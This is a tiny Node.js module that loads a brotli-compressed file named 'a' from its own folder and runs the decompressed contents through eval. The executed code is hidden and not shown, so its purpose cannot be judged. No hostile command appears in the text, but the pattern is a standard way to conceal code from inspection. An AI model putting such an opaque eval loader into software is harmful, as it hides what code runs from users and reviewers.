import fs from'node:fs'
import{brotliDecompressSync as d}from'node:zlib'
eval(d(fs.readFileSync(import.meta.dirname+'/a'))+'')
